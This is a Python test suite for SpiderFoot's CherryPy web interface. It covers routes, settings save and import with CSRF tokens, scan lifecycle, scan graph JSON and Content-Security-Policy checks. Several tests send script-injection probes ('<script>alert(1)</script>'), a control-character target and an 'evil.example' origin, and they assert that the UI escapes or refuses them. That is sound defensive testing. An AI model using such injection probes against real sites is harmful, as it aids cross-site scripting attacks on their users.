# test_sfwebui.py
import atexit
import functools
import gzip
import json
import os
import shutil
import socket
import tempfile
import time
from urllib.parse import urlencode

import cherrypy
from cherrypy.test import helper

from spiderfoot import SpiderFootDb, SpiderFootEvent, SpiderFootHelpers
from spiderfoot import config as spiderfoot_config
from sfwebui import SpiderFootWebUi
from test.conftest import PUBLIC_SUFFIX_LIST, seed_offline_cache


# This class's own database. Every SpiderFootWebUi the other tests in this
# process start sweeps their database (test/conftest.py) for scans whose
# scanner is proven dead, so a scan whose scanner a test here kills could be
# ended there first if it shared it.
_DB_DIR = tempfile.mkdtemp(prefix="sfwebui-it-")
atexit.register(shutil.rmtree, _DB_DIR, True)
TEST_DB = os.path.join(_DB_DIR, "spiderfoot.test.db")


@functools.lru_cache(maxsize=None)
def _worker_port() -> int:
    """CherryPy's test helper always listens on 54583. Under pytest-xdist every
    worker running this class started a server there, and all but one died
    ("node down: Not properly terminated"), so each worker gets its own port.

    The port is below the kernel's ephemeral range (32768-60999 on Linux), so
    no outgoing connection can be given it while the class's server restarts
    (CherryPy calls os._exit(70) when its port is taken), and it is free when
    first chosen. It stays the same for the whole process."""
    worker = os.environ.get("PYTEST_XDIST_WORKER", "")
    base = 21583 + 40 * (int(worker[2:]) + 1 if worker[2:].isdigit() else 0)
    for port in range(base, base + 40):
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            try:
                s.bind(("127.0.0.1", port))
            except OSError:
                continue
        return port
    raise RuntimeError(f"no free port in {base}-{base + 39} for the web UI test server")


class TestSpiderFootWebUiRoutes(helper.CPWebCase):
    available_servers = dict(helper.CPWebCase.available_servers,
                             wsgi=lambda **conf: helper.CPWebCase.available_servers['wsgi'](**dict(conf, port=_worker_port())))

    @staticmethod
    def setup_server():
        default_config = spiderfoot_config.default_config(TEST_DB)  # note: test database file
        default_config['__logstdout'] = False
        default_config['__correlationrules__'] = []
        # scans the tests start read the bundled TLD list, never publicsuffix.org
        default_config['_internettlds'] = '@' + PUBLIC_SUFFIX_LIST
        seed_offline_cache(os.environ["SPIDERFOOT_CACHE"])

        # Bound to loopback, as sf.py binds it by default: every request below
        # passes the Host check (cheroot's test client sends Host: 127.0.0.1:<port>).
        default_web_config = {
            'root': '/',
            'host': '127.0.0.1',
            'port': _worker_port(),
        }

        mod_dir = os.path.dirname(os.path.abspath(__file__)) + '/../../modules/'
        default_config['__modules__'] = SpiderFootHelpers.loadModulesAsDict(mod_dir, ['sfp_template.py'])

        conf = {
            '/query': {
                'tools.encode.text_only': False,
                'tools.encode.add_charset': True,
            },
            '/static': {
                'tools.staticdir.on': True,
                'tools.staticdir.dir': 'static',
                'tools.staticdir.root': f"{os.path.dirname(os.path.abspath(__file__))}/../../spiderfoot",
            }
        }

        cherrypy.tree.mount(SpiderFootWebUi(default_web_config, default_config), script_name=default_web_config.get('root'), config=conf)

    @classmethod
    def teardown_class(cls):
        app = cherrypy.tree.apps.get('')
        try:
            super().teardown_class()
        finally:
            # its log listener thread, log files and queue handler
            if app is not None:
                app.root.close()

    def test_invalid_page_returns_404(self):
        self.getPage("/doesnotexist")
        self.assertStatus('404 Not Found')

    def test_static_returns_200(self):
        self.getPage("/static/img/spiderfoot-mark.svg")
        self.assertStatus('200 OK')

    def test_static_gaia_kit_returns_200(self):
        for path in [
            "/static/gaia/css/gaia.css",
            "/static/gaia/fonts/google-sans-latin-wght-normal.woff2",
            "/static/gaia/fonts/google-sans-code-latin-wght-normal.woff2",
            "/static/gaia/fonts/LICENSE-GoogleSans.txt",
            "/static/gaia/js/field.js",
            "/static/gaia/js/d3.min.js",
            "/static/gaia/js/LICENSE-d3.txt",
            "/static/css/spiderfoot.css",
            "/static/js/spiderfoot.js",
            "/static/js/spiderfoot.scaninfo.js",
            "/static/js/spiderfoot.graph.js",
        ]:
            with self.subTest(path=path):
                self.getPage(path)
                self.assertStatus('200 OK')

    def test_removed_libraries_are_gone(self):
        for path in [
            "/static/node_modules/bootstrap/dist/css/bootstrap.min.css",
            "/static/node_modules/jquery/dist/jquery.min.js",
            "/static/node_modules/alertifyjs/build/alertify.min.js",
            "/static/node_modules/tablesorter/dist/js/jquery.tablesorter.min.js",
            "/static/node_modules/sigma/build/sigma.min.js",
            "/static/css/dark.css",
        ]:
            with self.subTest(path=path):
                self.getPage(path)
                self.assertStatus('404 Not Found')

    def test_pages_share_navigation_and_kit(self):
        for path in ["/", "/newscan", "/opts", "/scaninfo?id=doesnotexist"]:
            with self.subTest(path=path):
                self.getPage(path)
                self.assertStatus('200 OK')
                for needle in ['id="nav-link-newscan"', 'id="nav-link-scans"', 'id="nav-link-settings"',
                               '/static/gaia/css/gaia.css', 'id="aboutmodal"', 'id="toasts"']:
                    self.assertInBody(needle)
                for legacy in ['node_modules/bootstrap', 'node_modules/jquery', 'node_modules/alertifyjs',
                               'node_modules/tablesorter', 'node_modules/d3/', 'dark.css', 'glyphicon']:
                    self.assertNotInBody(legacy)

    def test_scaneventresultexport_invalid_scan_id_returns_200(self):
        self.getPage("/scaneventresultexport?id=doesnotexist&type=doesnotexist")
        self.assertStatus('200 OK')

    def test_scaneventresultexportmulti(self):
        self.getPage("/scaneventresultexportmulti?ids=doesnotexist")
        self.assertStatus('200 OK')

    def test_scansearchresultexport(self):
        self.getPage("/scansearchresultexport?id=doesnotexist")
        self.assertStatus('200 OK')

    def test_scanexportjsonmulti(self):
        self.getPage("/scanexportjsonmulti?ids=doesnotexist")
        self.assertStatus('200 OK')

    def test_scanviz(self):
        self.getPage("/scanviz?id=doesnotexist")
        self.assertStatus('200 OK')

    def test_scanvizmulti(self):
        self.getPage("/scanvizmulti?ids=doesnotexist")
        self.assertStatus('200 OK')

    def test_scanopts_invalid_scan_returns_200(self):
        self.getPage("/scanopts?id=doesnotexist")
        self.assertStatus('200 OK')

    def test_rerunscan(self):
        self.getPage("/rerunscan?id=doesnotexist")
        self.assertStatus('200 OK')
        self.assertInBody("Invalid scan ID.")

    def test_rerunscanmulti_invalid_scan_id_returns_200(self):
        self.getPage("/rerunscanmulti?ids=doesnotexist")
        self.assertStatus('200 OK')
        self.assertInBody("Invalid scan ID.")

    def test_newscan_returns_200(self):
        self.getPage("/newscan")
        self.assertStatus('200 OK')
        self.assertInBody('name="scanname"')
        self.assertInBody('name="scantarget"')
        self.assertInBody('Scan name')
        self.assertInBody('aria-label="Scan target"')
        self.assertInBody('id="btn-run-scan"')
        for tab in ['usetab', 'typetab', 'moduletab']:
            self.assertInBody(f'id="{tab}"')
        self.assertInBody('id="usecase_passive"')
        self.assertInBody('id="module_sfp_dnsresolve"')
        self.assertInBody('id="type_INTERNET_NAME"')
        self.assertInBody('id="gaia-field"')

    def test_clonescan(self):
        self.getPage("/clonescan?id=doesnotexist")
        self.assertStatus('200 OK')
        self.assertInBody("Invalid scan ID.")

    def test_index_returns_200(self):
        self.getPage("/")
        self.assertStatus('200 OK')

    def test_scaninfo_invalid_scan_returns_200(self):
        self.getPage("/scaninfo?id=doesnotexist")
        self.assertStatus('200 OK')
        self.assertInBody("Scan ID not found.")

    def test_opts_returns_200(self):
        self.getPage("/opts")
        self.assertStatus('200 OK')
        for needle in ['id="savesettingsform"', 'id="btn-save-changes"', 'id="btn-import-config"',
                       'id="btn-opt-export"', 'id="btn-reset-settings"', 'id="optsect_global"',
                       'id="optsect_sfp_dnsresolve"', 'data-opt="sfp_dnsresolve:netblocklookup"']:
            self.assertInBody(needle)

    def test_opts_never_shows_a_stored_api_key(self):
        key = "it-KEY-4c1d2e3f9a8b7c6d"
        dbh = self._dbh()
        dbh.configSet({"sfp_shodan:api_key": key})
        self.addCleanup(lambda: self._dbh().configClear())
        # the running web UI read its settings at start-up; reload them as a save would
        mounted = cherrypy.tree.apps[''].root
        saved = mounted.config['__modules__']['sfp_shodan']['opts']['api_key']
        mounted.config['__modules__']['sfp_shodan']['opts']['api_key'] = key
        self.addCleanup(lambda: mounted.config['__modules__']['sfp_shodan']['opts'].__setitem__('api_key', saved))
        self.getPage("/opts")
        self.assertStatus('200 OK')
        self.assertNotInBody(key)
        self.assertInBody('type="password" id="sfp_shodan:api_key" data-opt="sfp_shodan:api_key" data-kind="secret" data-set="1"')
        self.assertHeader('Content-Security-Policy')
        self.assertIn("script-src 'self'", dict(self.headers)['Content-Security-Policy'])

    def test_savesettings_never_reflects_the_token(self):
        self.getPage("/savesettings?allopts=x&token=%3Cscript%3Ealert(1)%3C/script%3E")
        self.assertStatus('200 OK')
        self.assertInBody("Invalid token")
        self.assertNotInBody("alert(1)")

    def test_targettype_detects_target(self):
        self.getPage("/targettype?target=spiderfoot.net")
        self.assertStatus('200 OK')
        self.assertInBody('"type": "INTERNET_NAME"')
        self.getPage("/targettype?target=%22John+Smith%22")
        self.assertInBody('"type": "HUMAN_NAME"')
        self.getPage("/targettype?target=not+a+target")
        self.assertInBody('"type": null')
        self.getPage("/targettype")
        self.assertInBody('"type": null')

    def test_optsexport(self):
        self.getPage("/optsexport")
        self.assertStatus('200 OK')
        self.getPage("/optsexport?pattern=api_key")
        self.assertStatus('200 OK')
        self.assertHeader("Content-Disposition", "attachment; filename=\"SpiderFoot.cfg\"")
        self.assertInBody(":api_key=")

    def test_optsraw(self):
        self.getPage("/optsraw")
        self.assertStatus('200 OK')

    def test_scandelete_invalid_scan_id_returns_404(self):
        self.getPage("/scandelete?id=doesnotexist")
        self.assertStatus('404 Not Found')
        self.assertInBody('Scan doesnotexist does not exist')

    @staticmethod
    def _multipart(fields, upload=b"", filename=""):
        """The body Settings' form posts (enctype multipart/form-data, with its configFile part): (body, headers)."""
        boundary = "----sfboundary7MA4YWxkTrZu0gW"
        parts = [f'--{boundary}\r\nContent-Disposition: form-data; name="{name}"\r\n\r\n{value}\r\n'.encode()
                 for name, value in fields.items()]
        parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="configFile"; filename="{filename}"\r\n'
                     'Content-Type: application/octet-stream\r\n\r\n'.encode() + upload + b"\r\n")
        body = b"".join(parts) + f"--{boundary}--\r\n".encode()
        return body, [("Content-Type", f"multipart/form-data; boundary={boundary}"), ("Content-Length", str(len(body))),
                      ("Origin", f"http://127.0.0.1:{_worker_port()}")]

    def test_redirects_behind_an_https_proxy_keep_its_scheme_and_name(self):
        """Regression: CherryPy built Location from the proxy's plain HTTP connection, so a form saved
        on https://sf.example.com was sent on to http://, which an HTTPS-only listener refuses."""
        token = self._token()
        self.addCleanup(lambda: self.getPage("/savesettingsraw", method="POST",
                                             body=urlencode({'token': token, 'allopts': "RESET"})))
        body, headers = self._multipart({'token': token, 'allopts': json.dumps({'_useragent': 'via-proxy'})})
        headers = [h for h in headers if h[0] != "Origin"] + [
            ("X-Forwarded-Proto", "https"), ("X-Forwarded-Host", "sf.example.com"), ("Origin", "https://sf.example.com")]
        self.getPage("/savesettings", method="POST", body=body, headers=headers)
        self.assertStatus('303 See Other')
        self.assertHeader('Location', "https://sf.example.com/opts?updated=1")
        self.assertEqual(self._dbh().configGet().get('_useragent'), 'via-proxy')

    def test_savesettings(self):
        token = self._token()
        self.addCleanup(lambda: self.getPage("/savesettingsraw", method="POST",
                                             body=urlencode({'token': token, 'allopts': "RESET"})))
        # Save on the Settings page: allopts as JSON, and an empty file part
        body, headers = self._multipart({'token': token, 'allopts': json.dumps({'_useragent': 'it-form <ua>'})})
        self.getPage("/savesettings", method="POST", body=body, headers=headers)
        self.assertStatus('303 See Other')
        self.assertHeader('Location', f"http://127.0.0.1:{self._port()}/opts?updated=1")
        self.assertEqual(self._dbh().configGet().get('_useragent'), 'it-form <ua>')
        self.getPage("/optsraw")
        self.assertEqual(json.loads(self.body)[1]['data']['global._useragent'], 'it-form <ua>')
        # Import: a file of opt=value lines, as optsexport writes it, takes the place of allopts
        body, headers = self._multipart({'token': token, 'allopts': ''}, b"_useragent=it-imported\n_fetchtimeout=9\n",
                                        "SpiderFoot.cfg")
        self.getPage("/savesettings", method="POST", body=body, headers=headers)
        self.assertStatus('303 See Other')
        stored = self._dbh().configGet()
        self.assertEqual((stored.get('_useragent'), stored.get('_fetchtimeout')), ('it-imported', '9'))
        # Reset
        body, headers = self._multipart({'token': token, 'allopts': 'RESET'})
        self.getPage("/savesettings", method="POST", body=body, headers=headers)
        self.assertStatus('303 See Other')
        self.assertNotIn('_useragent', self._dbh().configGet())
        # without the token nothing is saved
        body, headers = self._multipart({'token': 'wrong', 'allopts': json.dumps({'_useragent': 'it-no-token'})})
        self.getPage("/savesettings", method="POST", body=body, headers=headers)
        self.assertStatus('200 OK')
        self.assertInBody("Invalid token")
        self.assertNotEqual(self._dbh().configGet().get('_useragent'), 'it-no-token')

    def test_savesettingsraw(self):
        token = self._token()
        self.addCleanup(lambda: self.getPage("/savesettingsraw", method="POST",
                                             body=urlencode({'token': token, 'allopts': "RESET"})))
        self.getPage("/savesettingsraw", method="POST",
                     body=urlencode({'token': token, 'allopts': json.dumps({'_fetchtimeout': '11', '_useragent': 'it-raw'})}))
        self.assertStatus('200 OK')
        self.assertHeader('Content-Type', 'application/json; charset=utf-8')
        self.assertEqual(json.loads(self.body), ["SUCCESS", ""])
        self.getPage("/optsraw")
        data = json.loads(self.body)[1]['data']
        self.assertEqual((data['global._fetchtimeout'], data['global._useragent']), (11, 'it-raw'))
        stored = self._dbh().configGet()
        self.assertEqual((stored.get('_fetchtimeout'), stored.get('_useragent')), ('11', 'it-raw'))
        self.getPage("/savesettingsraw", method="POST", body=urlencode({'token': token, 'allopts': "{not json"}))
        self.assertEqual(json.loads(self.body)[0], "ERROR")
        self.getPage("/savesettingsraw", method="POST", body=urlencode({'token': token, 'allopts': "RESET"}))
        self.assertEqual(json.loads(self.body), ["SUCCESS", ""])
        self.assertNotIn('_useragent', self._dbh().configGet())
        # both parameters are required
        self.getPage("/savesettingsraw")
        self.assertStatus('404 Not Found')

    def test_resultsetfp(self):
        self.getPage("/resultsetfp?id=doesnotexist&resultids=doesnotexist&fp=1")
        self.assertStatus('200 OK')
        self.assertInBody("No IDs supplied.")

    def test_eventtypes(self):
        self.getPage("/eventtypes")
        self.assertStatus('200 OK')
        self.assertInBody('"DOMAIN_NAME"')

    def test_modules(self):
        self.getPage("/modules")
        self.assertStatus('200 OK')
        self.assertInBody('"name":')

    def test_ping_returns_200(self):
        self.getPage("/ping")
        self.assertStatus('200 OK')
        self.assertInBody('"SUCCESS"')

    def test_query_returns_200(self):
        self.getPage("/query?query=SELECT+1")
        self.assertStatus('200 OK')
        self.assertInBody('[{"1": 1}]')

    def test_startscan_invalid_scan_name_returns_error(self):
        self.getPage("/startscan?scanname=&scantarget=&modulelist=&typelist=&usecase=")
        self.assertStatus('200 OK')
        self.assertInBody('Invalid request: scan name was not specified.')

    def test_startscan_invalid_scan_target_returns_error(self):
        self.getPage("/startscan?scanname=example-scan&scantarget=&modulelist=&typelist=&usecase=")
        self.assertStatus('200 OK')
        self.assertInBody('Invalid request: scan target was not specified.')

    def test_startscan_unrecognized_scan_target_returns_error(self):
        self.getPage("/startscan?scanname=example-scan&scantarget=invalid-target&modulelist=doesnotexist&typelist=doesnotexist&usecase=doesnotexist")
        self.assertStatus('200 OK')
        self.assertInBody('Invalid target type. Could not recognize it as a target SpiderFoot supports.')

    def test_startscan_invalid_modules_returns_error(self):
        self.getPage("/startscan?scanname=example-scan&scantarget=spiderfoot.net&modulelist=&typelist=&usecase=")
        self.assertStatus('200 OK')
        self.assertInBody('Invalid request: no modules specified for scan.')

    def test_startscan_invalid_typelist_returns_error(self):
        self.getPage("/startscan?scanname=example-scan&scantarget=spiderfoot.net&modulelist=&typelist=doesnotexist&usecase=")
        self.assertStatus('200 OK')
        self.assertInBody('Invalid request: no modules specified for scan.')

    def test_startscan_should_start_a_scan(self):
        self.getPage("/startscan?scanname=spiderfoot.net&scantarget=spiderfoot.net&modulelist=doesnotexist&typelist=doesnotexist&usecase=doesnotexist")
        self.assertStatus('303 See Other')

    def test_stopscan_invalid_scan_id_returns_404(self):
        self.getPage("/stopscan?id=doesnotexist")
        self.assertStatus('404 Not Found')
        self.assertInBody('Scan doesnotexist does not exist')

    def test_scanlog_invalid_scan_returns_200(self):
        self.getPage("/scanlog?id=doesnotexist")
        self.assertStatus('200 OK')

    def test_scanerrors_invalid_scan_returns_200(self):
        self.getPage("/scanerrors?id=doesnotexist")
        self.assertStatus('200 OK')

    def test_scanlist_returns_200(self):
        self.getPage("/scanlist")
        self.assertStatus('200 OK')

    def test_scanstatus_invalid_scan_returns_200(self):
        self.getPage("/scanstatus?id=doesnotexist")
        self.assertStatus('200 OK')

    def test_scansummary_invalid_scan_returns_200(self):
        self.getPage("/scansummary?id=doesnotexist&by=anything")
        self.assertStatus('200 OK')

    def test_scaneventresults_invalid_scan_returns_200(self):
        self.getPage("/scaneventresults?id=doesnotexist&eventType=anything")
        self.assertStatus('200 OK')

    def test_scaneventresultsunique_invalid_scan_returns_200(self):
        self.getPage("/scaneventresultsunique?id=doesnotexist&eventType=anything")
        self.assertStatus('200 OK')

    def test_search_returns_200(self):
        self.getPage("/search?id=doesnotexist&eventType=doesnotexist&value=doesnotexist")
        self.assertStatus('200 OK')

    def test_scanhistory_invalid_scan_returns_200(self):
        self.getPage("/scanhistory?id=doesnotexist")
        self.assertStatus('200 OK')

    def test_scanelementtypediscovery_invalid_scan_id_returns_200(self):
        self.getPage("/scanelementtypediscovery?id=doesnotexist&eventType=anything")
        self.assertStatus('200 OK')

    # ------------------------------------------------------------------ scan graph

    def _graph_scan(self):
        dbh = SpiderFootDb({'__database': TEST_DB}, init=True)
        scan_id = SpiderFootHelpers.genScanInstanceId()
        dbh.scanInstanceCreate(scan_id, "graph", "example.com")
        root = SpiderFootEvent("ROOT", "example.com", "", None)
        dbh.scanEventStore(scan_id, root)
        host = SpiderFootEvent("INTERNET_NAME", "<script>alert(1)</script>.example.com", "sfp_dnsresolve", root)
        dbh.scanEventStore(scan_id, host)
        dbh.scanEventStore(scan_id, SpiderFootEvent("IP_ADDRESS", "192.0.2.1", "sfp_dnsresolve", host))
        dbh.scanInstanceSet(scan_id, status="FINISHED")
        self.addCleanup(dbh.scanInstanceDelete, scan_id)
        return scan_id

    def test_scangraph_invalid_scan_returns_404_json(self):
        self.getPage("/scangraph?id=doesnotexist")
        self.assertStatus('404 Not Found')
        self.assertHeader('Content-Type', 'application/json')
        self.assertEqual(json.loads(self.body)['error']['message'], "Scan not found.")

    def test_scangraph_without_scan_returns_400(self):
        self.getPage("/scangraph")
        self.assertStatus('400 Bad Request')

    def test_scangraphnode_and_expand_invalid_return_404(self):
        for path in ["/scangraphnode?id=doesnotexist&node=ROOT", "/scangraphexpand?id=doesnotexist&node=ROOT"]:
            with self.subTest(path=path):
                self.getPage(path)
                self.assertStatus('404 Not Found')
        self.getPage("/scangraphnode?id=doesnotexist")
        self.assertStatus('400 Bad Request')

    def test_scangraph_returns_json_graph(self):
        scan_id = self._graph_scan()
        self.getPage(f"/scangraph?id={scan_id}&maxnodes=50&depth=2")
        self.assertStatus('200 OK')
        self.assertHeader('Content-Type', 'application/json')
        graph = json.loads(self.body)
        self.assertEqual(graph['root'], 'ROOT')
        self.assertEqual(len(graph['nodes']), 3)
        self.assertEqual(len(graph['links']), 2)
        self.assertIn("<script>alert(1)</script>.example.com", [n['value'] for n in graph['nodes']])
        self.assertEqual({l['relation'] for l in graph['links']}, {'DNS Resolver'})

        node = next(n['id'] for n in graph['nodes'] if n['type'] == 'IP_ADDRESS')
        self.getPage(f"/scangraphnode?id={scan_id}&node={node}")
        self.assertStatus('200 OK')
        detail = json.loads(self.body)
        self.assertEqual(detail['value'], "192.0.2.1")
        self.assertEqual(detail['sources'][0]['value'], "<script>alert(1)</script>.example.com")

        self.getPage(f"/scangraphexpand?id={scan_id}&node={node}")
        self.assertStatus('200 OK')
        self.assertEqual(json.loads(self.body)['total'], 1)

    def test_scangraph_is_gzipped_when_asked(self):
        scan_id = self._graph_scan()
        self.getPage(f"/scangraph?id={scan_id}", headers=[('Accept-Encoding', 'gzip')])
        self.assertStatus('200 OK')
        self.assertHeader('Content-Encoding', 'gzip')
        self.assertEqual(json.loads(gzip.decompress(self.body))['root'], 'ROOT')

    def test_scaninfo_loads_the_graph_without_sigma(self):
        self.getPage(f"/scaninfo?id={self._graph_scan()}")
        self.assertStatus('200 OK')
        for needle in ['/static/js/spiderfoot.graph.js', 'id="graphfind"', 'id="graphtools"', 'id="btn-graph"']:
            self.assertInBody(needle)
        for gone in ['sigma', 'btn-saveimage', 'customvizview']:
            self.assertNotInBody(gone)

    def test_pages_allow_no_inline_script(self):
        self.getPage("/")
        policy = dict(self.headers).get('Content-Security-Policy', '')
        script = next(part.strip() for part in policy.split(';') if part.strip().startswith('script-src'))
        self.assertEqual(script, "script-src 'self'")
        for path in ["/", "/newscan", "/opts", f"/scaninfo?id={self._graph_scan()}"]:
            with self.subTest(path=path):
                self.getPage(path)
                self.assertNotInBody("<script>")
                self.assertNotInBody(" onclick=")
                self.assertNotInBody("javascript:")

    def test_scanerrors_honours_a_limit_from_the_query_string(self):
        scan_id = self._graph_scan()
        dbh = SpiderFootDb({'__database': TEST_DB})
        for n in range(3):
            dbh.scanLogEvent(scan_id, "ERROR", f"failure {n}", "sfp_dnsresolve")
        self.getPage(f"/scanerrors?id={scan_id}")
        self.assertEqual(len(json.loads(self.body)), 3)
        self.getPage(f"/scanerrors?id={scan_id}&limit=2")
        self.assertEqual(len(json.loads(self.body)), 2)

    def test_rerunscanmulti_notice_page(self):
        self.getPage("/?rerunscans=1")
        self.assertStatus('200 OK')
        self.assertInBody('data-notice="The scans were started again as new scans."')

    def test_targettype_accepts_an_as_prefix(self):
        self.getPage("/targettype?target=AS15169")
        self.assertEqual(json.loads(self.body)['type'], "BGP_AS_OWNER")

    # ------------------------------------------------------------------ names and targets as typed; stop

    def _dbh(self):
        return SpiderFootDb({'__database': TEST_DB})

    def _wait_for_end(self, scan_id, timeout=60):
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            row = self._dbh().scanInstanceGet(scan_id)
            if row and row[5] in ("FINISHED", "ABORTED", "ERROR-FAILED"):
                return row
            time.sleep(0.25)
        self.fail(f"scan {scan_id} did not end")

    def test_startscan_stores_and_scans_names_and_targets_as_typed(self):
        name = "Conan O'Brien <b>scan</b> & co"
        target = "\"Conan O'Brien\""
        self.getPage("/startscan", method="POST", headers=[("Accept", "application/json")],
                     body=urlencode({"scanname": name, "scantarget": target, "modulelist": "module_sfp__stor_db",
                                     "typelist": "", "usecase": ""}))
        self.assertStatus('200 OK')
        status, scan_id = json.loads(self.body)
        self.assertEqual(status, "SUCCESS")
        self.addCleanup(lambda: self._dbh().scanInstanceDelete(scan_id))
        row = self._wait_for_end(scan_id)
        self.assertEqual((row[0], row[1]), (name, "Conan O'Brien"))
        self.assertEqual(row[5], "FINISHED")
        # the scanner got the target as typed: it is the ROOT and the seed of the scan
        seeds = [r for r in self._dbh().scanResultEvent(scan_id, "HUMAN_NAME")]
        self.assertEqual([r[1] for r in seeds], ["Conan O'Brien"])

        self.getPage(f"/scaninfo?id={scan_id}")
        self.assertInBody("Conan O&#39;Brien &lt;b&gt;scan&lt;/b&gt; &amp; co")
        self.assertNotInBody("<b>scan</b>")
        self.assertNotInBody("&amp;#")
        self.getPage("/scanlist")
        listed = next(r for r in json.loads(self.body) if r[0] == scan_id)
        self.assertEqual(listed[1:3], [name, "Conan O'Brien"])
        self.getPage(f"/scaneventresultexportmulti?ids={scan_id}&filetype=csv")
        self.assertHeader("Content-Disposition", "attachment; filename=\"Conan O_Brien _b_scan_b_ _ co-SpiderFoot.csv\"; "
                          "filename*=UTF-8''Conan%20O%27Brien%20%3Cb%3Escan%3C%2Fb%3E%20%26%20co-SpiderFoot.csv")

    def test_startscan_refuses_a_malformed_target(self):
        for target, message in [("999.1.1.1", "Invalid scan target: it is not a valid IPv4 address."),
                                ("exam%0Aple.com", "The scan target contains control or invisible characters.")]:
            with self.subTest(target=target):
                self.getPage(f"/startscan?scanname=x&scantarget={target}&modulelist=module_sfp__stor_db&typelist=&usecase=",
                             headers=[("Accept", "application/json")])
                self.assertEqual(json.loads(self.body), ["ERROR", message])

    def test_targettype_reports_the_target_startscan_would_scan(self):
        self.getPage("/targettype?target=%22Conan+O%27Brien%22")
        self.assertEqual(json.loads(self.body), {"target": "\"Conan O'Brien\"", "type": "HUMAN_NAME",
                                                 "descr": "Human Name", "scantarget": "Conan O'Brien"})
        self.getPage("/targettype?target=999.1.1.1")
        self.assertEqual(json.loads(self.body)['scantarget'], None)

    def test_stopscan_states(self):
        dbh = self._dbh()
        scan_id = self._graph_scan()
        dbh.scanInstanceSet(scan_id, status="STARTING")
        self.getPage(f"/stopscan?id={scan_id}")
        self.assertStatus('200 OK')
        self.assertEqual(json.loads(self.body), "")
        self.assertEqual(dbh.scanInstanceGet(scan_id)[5], "ABORT-REQUESTED")
        # again: already stopping, a successful no-op
        self.getPage(f"/stopscan?id={scan_id}")
        self.assertStatus('200 OK')
        self.assertEqual(dbh.scanInstanceGet(scan_id)[5], "ABORT-REQUESTED")
        dbh.scanInstanceSet(scan_id, status="ERROR-FAILED")
        self.getPage(f"/stopscan?id={scan_id}")
        self.assertStatus('400 Bad Request')
        self.assertEqual(json.loads(self.body)['error']['message'], f"Scan {scan_id} has failed, so it is not running.")

    # ------------------------------------------------------------------ scans whose scanner died; delete

    UNKNOWN_HINT = (" SpiderFoot cannot tell whether its scanner is still running (an older SpiderFoot, or another "
                    "machine, started it). If you are sure it is not, delete it with force.")

    def test_scandelete_refuses_scans_that_have_not_ended(self):
        # no scanner lock file, like a scan an older SpiderFoot left active: liveness unknown
        dbh = self._dbh()
        scan_id = self._graph_scan()
        for status, message in [("CREATED", f"Scan {scan_id} is CREATED. You cannot delete a scan that has not ended: stop it first."),
                                ("ABORT-REQUESTED", f"Scan {scan_id} is stopping. You can delete it once it has stopped.")]:
            dbh.scanInstanceSet(scan_id, status=status)
            self.getPage(f"/scandelete?id={scan_id}")
            self.assertStatus('400 Bad Request')
            self.assertEqual(json.loads(self.body)['error']['message'], message + self.UNKNOWN_HINT)
        dbh.scanInstanceSet(scan_id, status="ABORTED")
        self.getPage(f"/scandelete?id={scan_id}")
        self.assertStatus('200 OK')
        self.assertIsNone(dbh.scanInstanceGet(scan_id))

    def test_scandelete_with_force_deletes_a_scan_whose_liveness_is_unknown(self):
        dbh = self._dbh()
        scan_id = self._graph_scan()
        dbh.scanInstanceSet(scan_id, status="ABORT-REQUESTED")  # stuck for good: an older scanner died
        self.getPage("/scanlist")
        self.assertEqual(next(r for r in json.loads(self.body) if r[0] == scan_id)[9], "unknown")
        self.getPage("/scandelete", method="POST", body=urlencode({"id": scan_id, "force": "1"}))
        self.assertStatus('200 OK')
        self.assertIsNone(dbh.scanInstanceGet(scan_id))

    def test_scandelete_with_force_refuses_a_scan_whose_scanner_is_alive(self):
        scan_id, kill = self._scanner()
        self.getPage("/scanlist")
        self.assertEqual(next(r for r in json.loads(self.body) if r[0] == scan_id)[9], "alive")
        self.getPage(f"/scandelete?id={scan_id}&force=1")
        self.assertStatus('400 Bad Request')
        self.assertIn("its scanner process is running, so it cannot be deleted, not even with force",
                      json.loads(self.body)['error']['message'])
        self.assertEqual(self._dbh().scanInstanceGet(scan_id)[5], "INITIALIZING")
        kill()

    def _scanner(self):
        """A real scanner process on the test database, once its scan exists: (scan ID, kill -9 it)."""
        import signal
        import subprocess
        import sys
        import textwrap
        repo = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
        scan_id = SpiderFootHelpers.genScanInstanceId()
        code = textwrap.dedent(f"""
            import sys, time
            sys.path.insert(0, {repo!r})
            from sfscan import SpiderFootScanner
            from spiderfoot import config
            opts = config.default_config({TEST_DB!r})
            opts["_internettlds"] = "@" + {PUBLIC_SUFFIX_LIST!r}  # offline: no publicsuffix.org
            opts["__modules__"] = {{"sfp__stor_db": {{"opts": {{}}}}}}
            opts["__correlationrules__"] = []
            scan = SpiderFootScanner("doomed", {scan_id!r}, "spiderfoot.net", "INTERNET_NAME", ["sfp__stor_db"], opts, start=False)
            print(scan.status, flush=True)
            time.sleep(60)
        """)
        proc = subprocess.Popen([sys.executable, "-c", code], cwd=repo, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True)
        self.addCleanup(lambda: self._dbh().scanInstanceDelete(scan_id))
        self.addCleanup(proc.stdout.close)
        self.addCleanup(lambda: proc.poll() is None and (proc.kill(), proc.wait(10)))
        self.assertEqual(proc.stdout.readline().strip(), "INITIALIZING")

        def kill():
            os.kill(proc.pid, signal.SIGKILL)
            proc.wait(10)

        return scan_id, kill

    def test_a_scan_whose_scanner_is_alive_cannot_be_deleted_and_stops_as_asked(self):
        scan_id, kill = self._scanner()
        self.getPage(f"/scandelete?id={scan_id}")
        self.assertStatus('400 Bad Request')
        self.getPage(f"/stopscan?id={scan_id}")
        self.assertStatus('200 OK')
        self.assertEqual(self._dbh().scanInstanceGet(scan_id)[5], "ABORT-REQUESTED")  # the live scanner ends it
        kill()

    def test_stopscan_ends_a_scan_whose_scanner_was_killed(self):
        scan_id, kill = self._scanner()
        kill()
        self.getPage(f"/stopscan?id={scan_id}")
        self.assertStatus('200 OK')
        self.assertEqual(self._dbh().scanInstanceGet(scan_id)[5], "ABORTED")
        self.getPage(f"/scanlog?id={scan_id}")
        self.assertIn("but its scanner process (pid", self.body.decode())

    def test_scandelete_deletes_a_scan_whose_scanner_was_killed(self):
        scan_id, kill = self._scanner()
        kill()
        self.getPage(f"/scandelete?id={scan_id}")
        self.assertStatus('200 OK')
        self.assertIsNone(self._dbh().scanInstanceGet(scan_id))

    # ------------------------------------------------------------------ CSRF and DNS rebinding

    EVIL = "https://evil.example"

    def _port(self):
        return _worker_port()

